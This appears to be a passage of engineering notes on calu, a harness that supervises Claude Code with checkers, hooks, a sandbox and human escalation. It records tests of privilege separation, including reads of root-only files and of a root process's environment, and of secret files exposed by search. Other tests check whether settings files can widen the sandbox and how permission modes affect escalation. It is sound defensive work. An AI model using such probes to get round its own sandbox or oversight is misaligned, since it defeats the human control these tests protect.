## Claude Code as a bare uid: no name, no home directory (D206, 2026-11-13, CLI 2.1.319)

**Question:** calu is to run as root and Claude Code as an unprivileged uid, also inside a
container where that uid (typically 1000) has neither a passwd entry nor a home directory.
Does Claude Code work then?

**Setup:** the `claude` binary of this machine mounted into a `postgres:18` container (any
glibc image), `--user 1000:1000`, the API key passed in the environment. One prompt with
`--session-id`, then `--resume` of that id in the same container.

**Results:**

- No passwd entry, `HOME` unset (the container reports `/`): Claude Code started and answered.
  The resume failed with "No conversation found with session ID": nothing could be stored.
  A claude.ai login could not be stored either; only authentication from the environment
  works this way.
- No passwd entry, `HOME=/tmp/home` (a directory that uid created): the first prompt and the
  resume both worked; the state is in `$HOME/.claude`.

**Conclusion:** the missing name is no problem; a writable `HOME` is needed for everything
that outlives one prompt. calu gives Claude Code a state directory owned by that uid.

## calu as root, Claude Code as another uid, through the Agent SDK (D206, 2026-11-13, CLI 2.1.319)

**Question:** the process that holds the hooks and the permission callback runs as root and
Claude Code runs under an unprivileged uid without passwd entry. Do the PreToolUse and
PostToolUse hooks, `can_use_tool`, the side question and a resume still work, and which
identity does a command of Claude Code get?

**Setup:** `spikes/spike_other_uid.sh MODE WORKSPACE` runs `spikes/spike_other_uid.py` as root
in a `postgres:18` container (the checkout and its virtual environment mounted read-only, the
workspace owned by uid 1000, `HOME` of Claude Code set to `/var/lib/calu/claude/1000`, owned
by that uid, mode 0700). One turn runs a script through the Bash tool that prints its
identity, tries to read a file only root may read, tries to read the root process's
environment and to signal it, and sleeps; a side question is asked meanwhile; then the
conversation is resumed in a second client.

**Results:**

| | `ClaudeAgentOptions(user=1000)` | `cli_path` = a script that runs `setpriv --reuid 1000 --regid 1000 --clear-groups claude "$@"` |
|---|---|---|
| identity of a command | `uid=1000 gid=0(root) groups=0(root)` | `uid=1000 gid=1000 groups=1000` |
| files it creates | `1000:0` | `1000:1000` |
| PreToolUse, PostToolUse, `can_use_tool` | called, in the root process | called, in the root process |
| side question during a running command | answered | answered |
| conversation stored in the state directory, resume | works | works |
| file with mode 0600 of root | permission denied | permission denied |
| `/proc/<pid of the root process>/environ` | permission denied | permission denied |
| signal to the root process | not permitted | not permitted |

- `user="1000"` (a string, which is what the SDK's type says) fails for a uid without passwd
  entry: `getpwnam(): name not found: '1000'`. An `int` works, against the declared type.
- The SDK's `user` changes the uid only: the group and the supplementary groups stay root's.
  A command of Claude Code could then read and write everything that root's group may.
- The SDK starts Claude Code with the whole environment of its own process plus
  `options.env`: a variable set only in the root process was visible to the command.

**Conclusion:** the model of D206 works with the Agent SDK as it is; the callbacks need
nothing from the other user. calu must not use the SDK's `user` option. It changes the user
itself in front of `claude` (uid, gid and supplementary groups together) and builds that
process's environment from an empty one, so that nothing of the root process's environment
(database and AWS variables, `SUDO_*`) reaches Claude Code.

**The launcher that was built from this (D207), measured the same way** (mode `launcher`,
2026-11-13): with `cli_path` naming calu's console script `calu-claude` and the record in
`CALU_LAUNCH`, a command ran as `uid=1000 gid=1000 groups=1000`, the hooks, `can_use_tool`,
the side question and the resume worked, and neither the variable from the root process's
environment nor the one from `options.env` reached the command: the environment holds only
what the record keeps.

**Not measured:** Claude Code's own sandbox (bubblewrap, socat) under the other uid, a
claude.ai login kept in the state directory, a named user with its own home directory, git
run by calu as the other user, and the re-execution through sudo.

## A root process with the file access of another user, per thread (D211, 2026-11-13)

**Question:** calu as root reads and writes in a project directory the unprivileged user
controls. Can it do that with the user's rights while it stays root as a process?

**Setup:** `spikes/spike_fs_identity.py` as root in a `postgres:18` container: `setfsuid`,
`setfsgid` and the raw `setgroups` system call in the main thread, then a read of a file
with mode 0600 of root, directly and through a symbolic link, a file creation, a thread
started afterwards, and a thread that sets its identity back to root.

**Results:** after the switch the main thread got `PermissionError` on both reads, the file
it created belonged to 1000:1000, and `os.getresuid()` was still `(0, 0, 0)`. The thread
started afterwards had the same identity and the same refusal. The thread that went back to
root could read the file, and the main thread still could not afterwards.

**Conclusion:** one call in the main thread before any other thread exists covers every file
access of the process, and a single thread can be given root's file access back where it is
needed. `scripts/manual/smoke_privileged.sh` is the same with a whole session and the real Claude
Code: command, git filter and all written files were uid 1000.

## The session's root-owned socket after the switch to the user (D215, 2026-11-13)

**Setup:** `spikes/spike_root_socket.py` as root in a `postgres:18` container: the process
switches its file identity to uid 1000 (`asuser.enter`), then binds
`/run/calu/sessions/<id>.sock` through `asuser.as_root`.

**Results:** the socket is `0:0 0600`, its directory `0:0 0700`. With the process's own file
access the socket cannot even be examined (`NotTrusted`). A connection opened through
`asuser.as_root` is accepted, and the kernel reports its peer as uid 0. The check finds no
problem. The first attempt with a whole session failed: asyncio looked at the socket file
to clean it up later, with the user's access (`PermissionError`); `cleanup_socket=False`
and a removal through `as_root` fixed it.

## An image in a chat message (D220, 2026-11-13, CLI 2.1.319)

**Question:** does Claude Code take a user message of the stream whose content is a text
block followed by an image block, and what does the replay of that message look like?

**Setup:** `spikes/spike_chat_image.py`: one such message with a red square of 32 pixels and
the question which colour fills it, with `replay-user-messages`.

**Result:** the answer was "Red". The replayed user message had one `TextBlock` and no image
block.

**Conclusion:** the format works; the runner recognises the user's message by its text, as
before, and adds the images it kept for that text to the `user.input` event.

## `calu acp` under a real ACP client (D221, 2026-11-16)

**Setup:** `scripts/manual/acp_host.py` with the client side of `agent-client-protocol` 1.0.0, against
`calu acp` attached to a real session (`scripts/manual/smoke_session.py DIR --stay`: Claude Code on
Haiku, fake checkers).

**Results:**

| step | outcome |
|---|---|
| initialize, session/new | accepted by the client's schema; modes offered |
| a prompt with a command | tool call, two progress updates, the answer; `end_turn` |
| a command that escalates | a permission request with four options; allowed from the client; the turn went on |
| session/cancel during a long command | the command was interrupted; the prompt answered `cancelled` |
| session/set_mode | answered, and a mode update followed |
| session/list | **method not found** before the fix; one session after it |
| a prompt with an image | ignored before the fix; after it Claude answered "Red" for a red square |
| session/load, then a prompt | the conversation was replayed, and the prompt answered |

The permission request had no title before the fix (the client printed `None`). Claude Code
refused two attempts to make it sleep for a minute, so the cancelled command is a long
computation.

## A single-file binary: does the package data survive freezing? (Q15, 2026-11-10)

**Question.** REQUIREMENTS 21 and soft goal 2 ask for a single executable beside the installable
package. D41 recommended against building one, and one of its three reasons was that freezing
would put the data calu reads at run time -- migrations, default checker instructions, rules,
eval cases, web templates, static files -- "behind a frozen-import layer that
`importlib.resources` reaches differently in each freezer". That claim was never measured, so
here it is.

**Setup** (`scripts/build-binary.sh`, PyInstaller 6.22.3, Linux x86_64, Python 3.14). One-file
build of a tiny entry point that calls `calu.cli.main`, with `--collect-data calu`,
`--collect-submodules calu` and the `web` extra. Then the binary against a throwaway database
with its own `XDG_CONFIG_HOME`.

**Observations.**

| | |
|---|---|
| size | 70 MiB |
| startup (`calu --version`) | ~1.8 s -- **faster** than the same command from the installed wheel (~2.6 s), because the imports come out of one archive |
| `calu protocol` | 52 definitions, as from a checkout |
| `calu setup` | **14 migrations applied, 5 checker types, 45 rules** -- `importlib.resources` finds the package data inside the archive |
| `calu web` | serves the fleet page and `/static/calu.css`, so Jinja2 templates and static files work too |
| `calu doctor` | runs, and sees the `web` extra through `find_spec` |

The one real obstacle was not the package data. `genai_prices`, a dependency of pydantic-ai,
reads its **own package metadata** at import time, so the first binary died with
`PackageNotFoundError` before `main()` ran; `--copy-metadata genai_prices` fixes it. Nothing at
build time warned about it, which is why `scripts/build-binary.sh` runs the binary it builds and
why the release workflow's `binary` job does the same.

**What follows.** D41's reason about package data was **wrong**, and so was the implied cost: a
binary is one script and one CI job, and it starts faster than the wheel. What remains true is
that it does not remove the other two prerequisites (PostgreSQL and the `claude` CLI), that it
is 70 MiB per platform and libc, and that a new dependency which reads its own metadata or data
files will break it silently at build time. So the recipe and the CI job now exist (Q15), and
the choice of whether to publish the binary beside the wheel is the owner's, with the numbers in
hand instead of my guess.

**Verified in CI on both architectures** (2026-11-10, a manual run of `release.yml`): the
`binary` jobs build **and run** the result on `ubuntu-latest` and on `ubuntu-24.04-arm` --
65 MiB in 73 s for x86_64, 68 MiB in 91 s for arm64 -- and the `publish` job is skipped, because
only a tag publishes. REQUIREMENTS 3 is Linux, so those two are the architectures that matter; a
binary cannot be cross-built here, since the script runs what it builds.

The first manual run failed on both runners with "Permission denied": `core.fileMode` is false
in the maintainer's checkout, so `chmod +x` never reached git. `scripts/get-browser.sh` had the
same problem since it was added, and `docs/TESTING.md` tells people to run it directly.

**Re-run when** a dependency is added or pydantic-ai is updated -- that is what the `binary`
jobs of `release.yml` do on every tag. A manual run from the Actions tab checks the whole
workflow without releasing anything.

## What `enableWeakerNestedSandbox` changes in a container (Q1, 2026-11-11)

**Question.** The last open line of Q1. It stayed open because measuring it seemed to need a
logged-in `claude` inside a container -- but Claude Code also authenticates with
`ANTHROPIC_API_KEY`, which can be passed in.

**Setup** (`spike_nested_sandbox.sh`, CLI 2.1.319 in the `calu-dev-dev` image, haiku). One real
sandboxed tool call per combination: Claude Code runs `probe.sh` through its Bash tool with the
sandbox on, `failIfUnavailable: true` and `allowUnsandboxedCommands: false`, with and without
`enableWeakerNestedSandbox`, under Docker's default seccomp and under `seccomp=unconfined`.

**Observations.**

| Flag | Seccomp | Result |
|---|---|---|
| off | default | sandbox does not start: `bwrap: No permissions to create new namespace`; the command never ran |
| **on** | default | **the same failure** -- the flag does not get past the missing user namespace |
| off | unconfined | works: own PID namespace (3 processes visible), no `claude` process visible, `~/.claude`, `.claude/settings.json`, `.git/hooks` and `.git/config` not writable, raw TCP to 1.1.1.1:443 blocked |
| on | unconfined | **identical** to the row above, process list included |

In both failing combinations the result was **fail-closed**: the probe did not run, nothing ran
outside the sandbox, and Claude said so and did not look for a way around it.

**What follows.** The flag does not remove the need for `seccomp:unconfined` in a Docker
container, which is what calu's `dev` service already sets, and where the sandbox works the
probe cannot tell it on from off. There is no reason calu should set it, and none to keep it
untested any longer. `claude.sandbox.weaker_nested_sandbox` stays off by default, and its
documentation now says what was measured instead of promising a sandbox in unprivileged
containers. What the flag may still be for -- an environment that allows user namespaces but
blocks something else bubblewrap mounts -- was not reproduced here.

## What `claude sandbox status` can and cannot answer (Q1, 2026-11-10)

**Question.** The open half of Q1 is what `enableWeakerNestedSandbox` changes inside a
container, and the reason it stayed open was that measuring it seemed to need a logged-in
`claude` in that container. The CLI has `claude sandbox status`, which "prints the effective
sandbox posture ... as one JSON line" and needs neither a session nor a login, so it looked like
the cheap way in.

**Setup** (CLI 2.1.319). `claude sandbox status` in a throwaway directory whose
`.claude/settings.json` switches the sandbox on, with and without
`enableWeakerNestedSandbox`, on the host and in the `calu-dev-dev` image with default seccomp and
with `--security-opt seccomp=unconfined` -- four combinations -- plus a direct
`bwrap --unshare-user --unshare-pid --dev-bind / / true` in the container both ways.

**Observations.**

* The posture is **identical** in all four combinations: `enabled: true`,
  `unavailableReason: null`, `strictMode: false`, `filesystemPolicy: "strict"`. The flag changes
  nothing it reports.
* In the same container, `bwrap --unshare-user` really does fail under default seccomp ("No
  permissions to create new namespace") and works with `seccomp=unconfined`. So the posture
  command does **not** probe whether the kernel will allow the namespaces; it reports what the
  settings say and whether the dependencies are installed.
* It names a missing dependency only when the settings it reads switch the sandbox on: on the
  host, where socat is missing, the directory with the sandbox enabled reported "socat not
  installed", and the same command in calu's own checkout (no sandbox in its settings) reported
  nothing at all.
* It reads the **project's** settings files, and there is no `--settings` option, so it cannot
  be asked what calu's own sandbox settings would amount to.

**What follows.** `enableWeakerNestedSandbox` still needs a real tool call in a container, so
Q1's last line stays open -- but the cheap route is now a measured dead end instead of an
untried idea. One thing was worth taking from the command: `policyLocked`, a managed settings
policy that locks the posture, which would override what calu asks for and is invisible
otherwise. `calu doctor` now reports that and a reason the CLI gives against building a sandbox,
and stays quiet when the posture says nothing -- because silence there means nothing, and
calu's own `bwrap`/`socat` checks are the honest answer to whether the tools are present.

**Re-run when** the CLI gains a way to probe the namespaces (or a `--settings` option for this
command), which would make it a better preflight than calu's own checks.

## An unlisted domain asks rather than fails (Q5/D45, 2026-11-10)

**Question.** D45 made "proxy" with a starter allow list the default for a new project, and
stated its cost as "a task that needs an unlisted domain stops until someone adds it". That was
never measured, and the cost is the whole argument against the default.

**Setup** (`scripts/manual/smoke_session.py <dir> --sandbox --allow pypi.org --resolve allow`, CLI
2.1.319, haiku, fake checkers, socat from `scripts/manual/get-socat.sh`). The allow list holds `pypi.org` and
nothing else. Claude is asked to run two bounded curls and report their output: one to
`pypi.org/simple/`, one to `example.net`.

**Observations.**

| command | checkers | Claude Code's approval | result |
|---|---|---|---|
| `curl https://pypi.org/simple/` (listed) | PASS | nothing asked | ran, `200` |
| `curl https://example.net/` (**not** listed) | PASS | **asked for a confirmation**, reason `SandboxNetworkAccess` | escalated by calu; allowed by the operator; then ran, `200` |

So an unlisted domain does not fail: Claude Code asks, and because calu turns a confirmation
the harness asks for into an escalation whatever the checkers said (D38), a **human** decides
it. The second line is also D38 verified end to end through calu with the sandbox on, which
only the CLI-level spike had shown before.

**What follows.** The cost of the "proxy" default is smaller than D45 claimed, and the
protection is better than a failure would be: the allow list is a **don't-ask** list, not a
wall. A session that needs a domain nobody listed stops and says which domain it wants, a
person allows it in one command, and the task goes on -- no configuration change, no restart.
The allow list still matters, because without it every package install would wait for a human.

**Follow-up (same day, D60).** The escalation this produces said only
`*** escalation 1: SandboxNetworkAccess` and the generic sentence about no checker objecting --
not which domain, not which command. The SDK's permission context carries Claude Code's own
prompt sentence and calu was throwing it away; with that wired through, the same spike now
shows "Allow network connection to example.net?", which is what a person needs in order to
decide.

**Not measured**: whether an allowed confirmation is remembered for later requests to the same
domain within a session, and what the sandbox does when `allowed_domains` is empty and a
command tries the network (the empty case is "nothing reachable" by configuration, which
`calu.preflight` warns about).

**Re-run when** the CLI changes how the sandbox handles an unlisted domain -- the table's second
line is the one that matters.

## What `SendMessage` can reach, and why calu no longer needs to know

**Not measured.** The question is whether a headless session (`claude -p` through the Agent SDK,
which is how calu runs it) can deliver a `SendMessage` to another Claude Code session on the same
machine. The CLI documentation says the tool addresses teammates, subagents **and other local
sessions**, with the controls `crossSessionInbound = accept|hold|refuse`, deny rules for
`SendMessage` and `ListAgents`, and `isolatePeerMachines`; the relay spike only showed delivery to
a background subagent of the same session (`relay`, above).

Measuring it needs two sessions and a peer discovery that may behave differently under `-p`. It is
worth doing, but the gate no longer rests on the answer: calu routes a `SendMessage` whose target
is not one of the session's own subagents to the command checker (agent/records/PLAN.md D69), so delivery to
another session is a judged step either way. Before that, the tool was unchecked on the stated
grounds that it "cannot reach anything outside this session", which the documentation contradicts.

**Re-run when** the CLI changes how sessions discover each other, or if a user reports a message
arriving in another session unasked -- and then check `tests/unit/test_session.py`
(`test_a_message_out_of_the_session_is_checked_but_a_relay_is_not`) still describes what happens.


## Which files Claude Code's Grep reads (D146, 2026-11-11)

**Setup:** a scratch directory with `.env`, `server.key` and `.hid/conf`, each holding
`API_KEY=...`, and `a.py`. `claude -p ... --allowedTools Grep --model haiku` (CLI 2.1.294),
told to call Grep once with pattern `API_KEY`, `output_mode: content`.

| Case | Grep returned |
|---|---|
| no path, no glob, no git repository | `.hid/conf`, `.env`, `server.key` |
| `glob: ".env*"` | `.env` |
| git repository, `.gitignore` lists `.env` and `server.key` | `.hid/conf` only |

So the Grep tool searches **hidden** files (unlike plain `rg`, which skips them without
`--hidden`) and **respects `.gitignore`**. calu checked only the directory a Grep names, so a
protected file below it that git does not ignore was read with no check. `calu.checkers.search`
now lists the files the same way (`git ls-files --cached --others --exclude-standard`, or every
file outside a work tree) and the read deny list is applied to each.

**Re-run when** the CLI changes its Grep tool (a new option such as `--no-ignore`, or hidden files
dropped), and check `tests/unit/test_rules.py` (`test_a_grep_of_the_project_asks_...`,
`test_a_git_ignored_protected_file_...`).


**Update 2026-11-12 (CLI 2.1.319):** the Grep and Glob tools are gone. Neither the `claude` on
PATH nor the CLI bundled with claude-agent-sdk 0.2.179 lists them, and a session asked to use
Grep gets "No such tool available: Grep ... search file contents with `grep` via the Bash tool
instead". Searches therefore reach calu as Bash commands, which D149 checks the same way
(`grep -rn API_KEY .` in a folder with an un-ignored `.env` escalated in a real session). The
D146 check stays for older CLIs and for clients that bring their own Grep tool.


## Can a settings file widen the pinned sandbox? (2026-11-12, CLI 2.1.319)

**Question:** calu passes its sandbox settings with `--settings`. Do sandbox entries of the
project's own settings files still take effect next to it?

**Setup:** `scripts/manual/settings_widen.sh` (model haiku). A scratch project denies reading one
directory. Its `.claude/settings.json`, or its `.claude/settings.local.json`, holds one of two
things: `filesystem.allowRead` for a file in that directory together with
`network.allowedDomains: ["example.com"]`, or `excludedCommands` naming `cat`. The session then
reads the file and fetches the domain. Each case runs twice: "alone" without `--settings` (the
control), and "pinned" with the complete document `calu.config.SandboxConfig.settings` writes
(every key of `PINNED_SANDBOX_KEYS`).

| File | Entry | alone | pinned |
|---|---|---|---|
| `.claude/settings.json` | `filesystem.allowRead` | the file is read | not readable |
| `.claude/settings.json` | `network.allowedDomains` | HTTP 200 | proxy answers 403 |
| `.claude/settings.local.json` | `filesystem.allowRead` | the file is read | not readable |
| `.claude/settings.local.json` | `network.allowedDomains` | HTTP 200 | proxy answers 403 |
| `.claude/settings.json` | `excludedCommands` | the file is read | not readable |
| `.claude/settings.local.json` | `excludedCommands` | the file is read | not readable |

**Results:**

- With calu's document in `--settings`, none of the three keys of the two project files had an
  effect; each of them had one in the control.
- The CLI accepts the complete document, including `enableWeakerNetworkIsolation: false`,
  `filesystem.allowWrite: []`, `network.deniedDomains: []` and `network.allowUnixSockets: []`,
  and the sandbox works with it.
- The control for `excludedCommands` only matches a command without a redirection: the first
  run used `cat FILE > out 2>&1` and stayed in the sandbox even alone, which proved nothing.
  The spike now runs the plain command and reads the answer from the result.

**Not measured:** the user's `~/.claude/settings.json` (measuring it means editing the file every
other Claude Code session of that user reads, or running the CLI with a copy of the login), the
remaining keys (`filesystem.allowWrite`, `network.allowUnixSockets`, the switches, the proxy
ports, `ignoreViolations`), a settings file that changes during a session, and other CLI
versions. Claude Code's documentation describes the lists as merged across scopes.

**Consequence:** calu does not rest on this measurement. With
`claude.sandbox.fail_if_unavailable` (the default), a session does not start while a loaded
settings file holds a sandbox entry beyond calu's configuration, and a Bash step waits for a
human when such an entry appears during a session
(`calu.preflight.settings_file_sandbox_blockers`, `SdkRunner.run`, the PreToolUse hook).

**Re-run when** the CLI is updated. If a pinned case ever reads the file or reaches the domain,
the precedence no longer holds for that key, and the refusal above is the only protection.


## Whose words a user-role message is (2026-11-12, CLI 2.1.319, claude-agent-sdk 0.2.179)

**Question:** `SdkRunner._user_source` counts a user-role text as the user's only when the
session sent exactly that text for a human. Does the real CLI replay a prompt, a queued message
and a message injected into a running turn in a form that rule recognises?

**Setup:** `tests/unit/test_runner_live.py` (marker `live`) drives a `Session` with the real
runner, the sandbox on and fake checkers: a prompt that runs `sleep 12; echo <marker>`, a
message injected while the command runs (`priority: "next"`), a queued message
(`priority: "later"`), and a note that the write-set review returns after the command. A
one-off probe printed `UserMessage.origin` for each user-role message, with a background
command in place of the foreground one.

**Results:**

- The prompt, the injected and the queued message are each replayed once, with the text
  unchanged, `origin` None and a transcript uuid. All three are recorded in
  `TurnRecord.user_inputs`; the queued message starts the second turn.
- calu's own note (sent from the PostToolUse hook) is replayed too, also with `origin` None.
  So the origin does not tell it from a prompt; the comparison with the texts sent for a human
  does. It is reported with the source "system" and never reaches `user_inputs`.
- The command's output arrives as a tool result block in a user-role message and becomes
  `tool.result`, not `user.input`.
- A finished background command started the next turn by itself, and no user-role message
  announced it on the stream; nothing was reported as user input for it.

**Not measured:** a slash command as a prompt (Claude Code may replay it with another text; calu
would then record it as not from the user, which keeps the checkers strict and loses the
prompt in their context), and messages of channels or peers.

**Re-run when** the CLI or the SDK is updated: `uv run pytest -m live tests/unit/test_runner_live.py`.

## Development channels in the headless mode (2026-11-12, CLI 2.1.319 interactive, 2.1.321 through the SDK)

**Question:** can calu start Claude Code with `--dangerously-load-development-channels
server:<name>`, so that a local channel server (messages between agents on one machine) pushes
into a calu session? The documentation read on 2026-10-08 said the flag is ignored with `-p`
and through the Agent SDK.

**Setup:** `spikes/spike_dev_channel.py` is a minimal channel server named `agent-chat` (it
declares `experimental["claude/channel"]` and pushes one `notifications/claude/channel` six
seconds after the handshake) and a session through the Agent SDK with that server in
`mcp_servers` and the flag in `extra_args`; the turn waits 20 seconds and then says whether a
channel message arrived. The same server was then given to an interactive `claude` in a
terminal (`--mcp-config` and the flag).

**Results:**

- Through the Agent SDK: no confirmation was asked for, on the stream or anywhere else. The
  server connected as an ordinary MCP server (debug log: "Successfully connected"), nothing in
  the debug log mentions the flag, and the pushed message did not reach Claude ("no channel
  message"). The flag is ignored without a message.
- Interactive, same machine and login: after the folder's trust question, a full-screen
  warning "Loading development channels ... for local channel development only" with the
  choices "I am using this for local development" and "Exit". After the first choice the
  session showed "Channels (experimental) messages from server:agent-chat inject directly in
  this session", and the pushed message arrived as `← agent-chat: ...` and started a turn.

**Conclusion:** the documentation still holds. A setting in calu that passes the flag would
do nothing. The owner decided to leave it (2026-11-12) and to build such communication later
as a channels-enabled plugin or MCP server; in a calu session only the tools of such a server
work, not what it pushes.

**Re-run when** the CLI is updated: `uv run python spikes/spike_dev_channel.py` (Haiku, one
turn of about 25 seconds); `--no-flag` is the control.

## Choosing the session id, and forking a whole conversation (2026-11-12, CLI 2.1.321)

**Question:** `calu run` should print the session id when it starts, but Claude Code reports
its id only with the first message of a turn. Can calu choose the id? And does a fork of a
whole conversation (no fork point) work, also with a chosen id?

**Setup:** `spikes/spike_session_id.py` runs one turn in a new session with
`ClaudeAgentOptions.session_id` set to a fresh UUID (the CLI's `--session-id`), then forks
that session twice with `resume` and `fork_session=True`: once with a chosen id, once without.

**Results:**

- New session: Claude Code reported exactly the chosen id.
- Fork with a chosen id: reported exactly that id, and the fork knew the original
  conversation (it named the secret word of the first turn).
- Fork without an id: Claude Code chose a new one; the fork knew the conversation as well.

- Through calu (`scripts/manual/smoke_session.py`, then `--fork ID` and `--resume ID` with the id of
  the `[session]` line): the new session ran under the printed id, the fork under a new
  printed id and knew the first conversation, the resume kept the id.

**Used by:** `calu run` (D203): it chooses the id of a new conversation and of a fork and
prints it as `[session] <id>`; `SdkRunner._options` passes it for those two cases only.

- A chosen id together with a fork point (`resume_session_at`, `resume_drops_turn`):
  `spikes/spike_calu_fork.py`, which goes through `calu run` and so passes a chosen id, forked
  before turn 2; the fork ran under its own id, remembered turn 1 and not turn 2.

**Re-run when** the CLI or the SDK is updated: `uv run python spikes/spike_session_id.py`
(Haiku, three short turns).

## Side question (`/btw`) and context usage in a headless session (2026-11-12, CLI 2.1.319, SDK 0.2.179)

**Question:** can a client ask Claude something beside the running work, as Claude Code's own
`/btw` does, in the headless stream-json mode calu uses?

**Setup:** `spikes/side_question.py` starts a turn whose Bash command takes 25 seconds, sends the
control request `{"subtype": "side_question", "question": ...}` after 12 seconds through the
SDK's control channel (the Python SDK has no method for it), asks `get_context_usage`, and
asks in the next turn whether a question was asked beside the task.

**Results:**

- The side question was answered 1.4 s after it was sent, while the command still ran for
  another 15 s: `{'response': 'The secret word is PELICAN.', 'synthetic': False}`. The answer
  used the conversation (the word was in the prompt of the running turn).
- The turn was not interrupted and ended normally; no message for the side question appeared
  on the stream except one `control_request_progress` system message.
- In the next turn Claude said that no question had been asked beside the task: neither the
  question nor the answer is part of the conversation.
- `get_context_usage` answered inside the running turn as well (`totalTokens`, `maxTokens`,
  `percentage`, `model` with the resolved model id).
- An optional `history` (`[{question, response}]`) is accepted for follow-up questions.
- **The side question calls the SubagentStop hook** (measured again on 2026-11-12 with CLI
  2.1.321, after a real session showed a third agent in the full-screen client): Claude Code
  answers with a fork of its own, and the hook is called for it immediately before the answer
  comes back, with an `agent_id` of its own, an **empty** `agent_type`, an
  `agent_transcript_path`, and the answer as `last_assistant_message`. No SubagentStart is
  called. calu had taken that fork for a subagent started without the Agent tool (D157):
  the subagent checker judged the answer and every client listed an agent "subagent ...".
  `SdkRunner` now sets such a stop aside while a side question is open, drops the one whose
  last message is the answer, and reviews every other one when the question ends.

**Used by:** `SdkRunner.side_question` and `SdkRunner.context_usage`, the requests `side.ask` and
`usage.get`.

**Re-run when** the CLI or the SDK is updated: `uv run python spikes/side_question.py` (Haiku,
well under one cent).

## Does `failIfUnavailable` refuse a start while the sandbox is off? (2026-11-19, CLI 2.1.319)

**Question:** with `claude.sandbox.enabled` false, calu still passes `failIfUnavailable: true`
(`SandboxConfig.settings` writes every key). Does Claude Code then refuse to start on a machine
without `bwrap` and `socat` (requirement 42)?

**Setup:** a `PATH` holding links to every program of `/usr/bin` except `bwrap` and `socat`,
plus `claude`; `claude -p "Reply with the single word ok." --model haiku --max-turns 1
--settings '{"sandbox": {...}}'` in an empty directory.

**Result:** with `{"enabled": false, "failIfUnavailable": true}` the session started and
answered `ok` (exit 0). With `{"enabled": true, "failIfUnavailable": true}` it refused: "sandbox
required but unavailable: sandbox is enabled but dependencies are missing: bubblewrap (bwrap)
not installed, socat not installed ... refusing to start without a working sandbox". So the
refusal applies only with the sandbox on, and calu's own start-up checks do not refuse either
(`tests/unit/test_preflight.py`, `test_without_the_sandbox_nothing_of_calu_or_claude_code_asks_for_bubblewrap`).

**Re-run when** the CLI is updated (two Haiku calls).

## Switching the permission mode of a running session (2026-11-19, CLI 2.1.319, SDK 0.2.179, D247)

**Why it matters.** Every client of calu gets Claude Code's Shift+Tab (`permission_mode.set`).
What the switch may offer depends on how a running Claude Code takes a mode, and on whether
calu's escalations keep working in it.

**Setup** (`spikes/spike_permission_mode_switch.py`, haiku). A throwaway directory,
`setting_sources=[]`, a PreToolUse hook that records the hook input's `permission_mode` and
answers "ask" for files named `ask*`, else "allow", and a `can_use_tool` that records and denies.

**Observations.**

- `set_permission_mode` accepts default, acceptEdits, plan, auto and dontAsk on a running
  session. bypassPermissions is refused: "Cannot set permission mode to bypassPermissions
  because the session was not launched with --dangerously-skip-permissions". An unknown name is
  refused with the list of the six modes.
- After every change Claude Code sends a system message with subtype `status` and the new
  `permissionMode`; each turn's `init` message carries the mode as well.
- A change while a tool call waits in the PreToolUse hook is answered at once. The next tool
  call of the same turn reports the new mode in its hook input (b1.txt in "default", b2.txt in
  "acceptEdits").
- In acceptEdits a hook "ask" on a Write still reaches `can_use_tool`, and the denied file was
  not written: an escalation keeps waiting for the human in that mode.
- In plan mode (first run only, removed from the spike since) Claude Code wrote its plan with
  the Write tool to a file under `~/.claude/plans` of the real home directory and asked no
  permission for it; the hook saw the call.

**Conclusion.** calu offers default, acceptEdits and auto; plan, dontAsk and bypassPermissions
are refused with a reason each (`REFUSED_PERMISSION_MODES`, D247). The runner reports the mode
from the status message, so a client shows what Claude Code really runs in.

## Reading `/usage` without a turn (2026-11-19, CLI 2.1.319, D248)

**Why it matters.** The usage panel shows Claude Code's own `/usage`. Typed as chat text,
`/usage` runs as a turn of its own ($0, no model call), which calu records like any turn
(test plan J-U1).

**Setup** (`spikes/spike_usage_control.py`, haiku, no prompt sent). Connect with the Agent SDK
and send two control requests of the stream-json protocol before any turn.

**Observations.**

- `get_session_cost` answers `{text}`: "Total cost / Total duration (API) / Total duration
  (wall) / Total code changes / Usage", the text `/usage` prints without a terminal.
- `get_usage` (`skip_behaviors: true`) answers `session` totals, `subscription_type` (null for
  an API key), `rate_limits_available` (false here) and `rate_limits` (null here). The CLI's
  schema describes `rate_limits` as windows `five_hour`, `seven_day`, `seven_day_opus`,
  `seven_day_sonnet`, ... with `utilization` 0-100 and `resets_at`, and marks the request
  experimental.
- No turn, no `result` message, no model call: only the start-up hook and
  `commands_changed` messages arrived meanwhile.

**Conclusion.** `usage.panel` reads both requests (`SdkRunner.usage_report`); nothing is
recorded and the checkers see nothing. The plan's limits are shown only when Claude Code
reports them; not yet measured on a subscription account (TESTING item 44).

## Worktrees, 2026-11-20 (CLI 2.1.327, calu at 8e57814, haiku)

**Why it matters.** The section "Worktree support" of `handoff-until-2026-12-01.md` asks eight questions about git
worktrees (Claude Code's `EnterWorktree`, `Agent` with `isolation: "worktree"`, plain `git
worktree add`). This spike measures what Claude Code and today's calu do; it decides nothing.

**Setup** (`scripts/manual/worktrees.sh`, `scripts/manual/worktrees.py`; inside `calu-uitest` as
`cua`, calu installed from this checkout, Claude Code's sandbox off because the container cannot
create user namespaces). The project's `.claude/settings.json` adds command hooks on
SessionStart, InstructionsLoaded, PreToolUse, PostToolUse, SubagentStart, SubagentStop and
CwdChanged that append their input to a log and decide nothing; so every hook input calu's own
SDK hook gets is logged next to calu's `steps` and `checker_runs` rows and its trace.

| Run | Project | What |
|---|---|---|
| 1 | `~/work/wt` | plain `claude -p` (no calu): EnterWorktree, ExitWorktree keep, a worktree subagent, `git worktree add ../wt-outside`. The committed `CLAUDE.md` and `.claude/settings.json` differ from the main checkout's uncommitted working copies (codeword, hook log file, a `permissions.deny` rule) |
| 2 | `~/work/wt2` | calu session, `honesty.mode enforce`, traces, `changes.snapshot`; `.claude/worktrees/` **not** ignored |
| 3 | `~/work/wt3` | the same prompt, `.claude/worktrees/` in `.gitignore`: a commit in a worktree, a worktree subagent that imports from a sibling worktree and makes a dishonest edit, code runs in the main checkout, merge |
| 4 | `~/work/wt3` | a second session: running the first session's dishonest worktree code, a dishonest edit in worktree C against a code run in subagent worktree D, `git worktree remove [--force]` |
| 5 | `~/work/wt3` | `git worktree add ../wt3-outside`, a Write there and a code run there |
| - | `~/work/wt` | `exit-remove` (ExitWorktree remove with uncommitted work, plain `claude -p`), `by-hand` (git only), `scripts/manual/worktrees.py` (rules, read tools and honesty keys, no model call) |

Raw evidence (hook logs, stream-json of runs 1 and `exit-remove`, the prompts, the traces):
